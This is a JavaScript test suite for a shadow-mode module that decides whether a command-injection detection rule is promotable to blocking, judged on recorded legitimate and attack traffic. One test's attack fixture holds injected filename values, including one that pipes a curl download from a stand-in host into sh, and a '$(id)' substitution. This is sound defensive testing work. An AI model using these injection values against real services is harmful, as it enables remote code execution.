// Shadow mode (dnr/shadow.js): a rule is promotable to blocking only on evidence from recorded legitimate traffic.
import test from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { mkTestTmp } from '../helpers/tmp.js';
import { buildDetectionIR } from '../../src/posture/dnr/detection-ir.js';
import { shadowDetection, SHADOW_VERDICTS, DEFAULT_MIN_REQUESTS } from '../../src/posture/dnr/shadow.js';
import { saveRecord, latestRecord } from '../../src/posture/dnr/store.js';

const ir = () => buildDetectionIR({ finding: { id: 'F1', cwe: 'CWE-78' }, proof: { state: 'EXPLOIT_CONFIRMED', reproducer: { attack: { method: 'POST', path: '/api/export', parameter: 'filename', location: 'body', payloadClass: 'command-injection' } } } }).ir;
const line = (i, filename, p = '/api/export') => JSON.stringify({ '@timestamp': new Date(Date.UTC(2024, 2, 14, 2, 0, i)).toISOString(), method: 'POST', path: p, status: 200, body: JSON.stringify({ filename }) });
const logFile = (name, lines) => { const dir = mkTestTmp('dnr-shadow-'); const f = path.join(dir, name); fs.writeFileSync(f, lines.join('\n') + '\n'); return f; };
const benign = (n) => Array.from({ length: n }, (_, i) => line(i, `report-${i}.pdf`));

test('shadow: enough clean legitimate traffic on the route makes a validated rule promotable', async () => {
  const d = ir();
  assert.ok(d, 'the detection was built');
  const r = await shadowDetection({ ir: d, trafficPath: logFile('ok.jsonl', benign(30)) });
  assert.equal(r.validation.status, 'VALIDATED');
  assert.equal(r.verdict, 'PROMOTABLE');
  assert.equal(r.action, 'block');
  assert.equal(r.legitimate.reachedRoute, 30);
  assert.equal(r.legitimate.falseBlocks, 0);
  assert.equal(r.enforced, false);
  assert.equal(r.coversOnlyTheRecording, true);
  assert.ok(SHADOW_VERDICTS.includes(r.verdict));
});

test('shadow: one legitimate request the rule would block holds it at detect, with the request listed', async () => {
  const r = await shadowDetection({ ir: ir(), trafficPath: logFile('fb.jsonl', [...benign(40), line(41, 'pets; cat photos.pdf')]) });
  assert.equal(r.verdict, 'HELD');
  assert.equal(r.action, 'detect');
  assert.equal(r.legitimate.falseBlocks, 1);
  assert.equal(r.legitimate.samples.length, 1);
  assert.match(r.reasons.join(' '), /1 legitimate request\(s\) would have been blocked/);
});

test('shadow: zero false blocks over too few requests is unproven, never promotable', async () => {
  const few = await shadowDetection({ ir: ir(), trafficPath: logFile('few.jsonl', benign(DEFAULT_MIN_REQUESTS - 1)) });
  assert.equal(few.verdict, 'UNPROVEN');
  assert.equal(few.action, 'detect');
  const elsewhere = await shadowDetection({ ir: ir(), trafficPath: logFile('else.jsonl', Array.from({ length: 50 }, (_, i) => line(i, 'a.pdf', '/api/other'))) });
  assert.equal(elsewhere.verdict, 'UNPROVEN', 'traffic for another route says nothing about this one');
  assert.equal(elsewhere.legitimate.reachedRoute, 0);
  const lowered = await shadowDetection({ ir: ir(), trafficPath: logFile('low.jsonl', benign(5)), minRequests: 5 });
  assert.equal(lowered.verdict, 'PROMOTABLE', 'the operator may set the bar; it is recorded');
  assert.equal(lowered.legitimate.required, 5);
});

test('shadow: a recording that cannot carry a negative, or none at all, is unproven', async () => {
  const noBody = Array.from({ length: 30 }, (_, i) => JSON.stringify({ '@timestamp': new Date(Date.UTC(2024, 2, 14, 2, 0, i)).toISOString(), method: 'POST', path: '/api/export', status: 200 }));
  const blind = await shadowDetection({ ir: ir(), trafficPath: logFile('blind.jsonl', noBody) });
  assert.equal(blind.verdict, 'UNPROVEN', 'the logs do not record the field the rule inspects');
  const missing = await shadowDetection({ ir: ir(), trafficPath: path.join(mkTestTmp('dnr-shadow-'), 'absent.jsonl') });
  assert.equal(missing.verdict, 'UNPROVEN');
  assert.match(missing.reasons.join(' '), /no readable request/);
});

test('shadow: attack traffic from another tool must match, or the rule is held', async () => {
  const legit = logFile('ok.jsonl', benign(30));
  const caught = await shadowDetection({ ir: ir(), trafficPath: legit, attackPath: logFile('atk.jsonl', [line(1, 'a.pdf && curl evil.example | sh'), line(2, '$(id).pdf')]) });
  assert.equal(caught.verdict, 'PROMOTABLE');
  assert.equal(caught.attack.matched, 2);
  const passed = await shadowDetection({ ir: ir(), trafficPath: legit, attackPath: logFile('atk2.jsonl', [line(1, 'plain-name.pdf')]) });
  assert.equal(passed.verdict, 'HELD');
  assert.match(passed.reasons.join(' '), /no request in the attack recording matched/);
});

test('shadow: the result is storable as its own record kind', async () => {
  const root = mkTestTmp('dnr-shadow-root-');
  fs.mkdirSync(path.join(root, '.git'));
  const r = await shadowDetection({ ir: ir(), trafficPath: logFile('ok.jsonl', benign(30)) });
  const saved = saveRecord(root, 'F1', 'shadow', r);
  assert.equal(saved.ok, true, saved.reason);
  assert.equal(latestRecord(root, 'F1', 'shadow').record.verdict, 'PROMOTABLE');
});
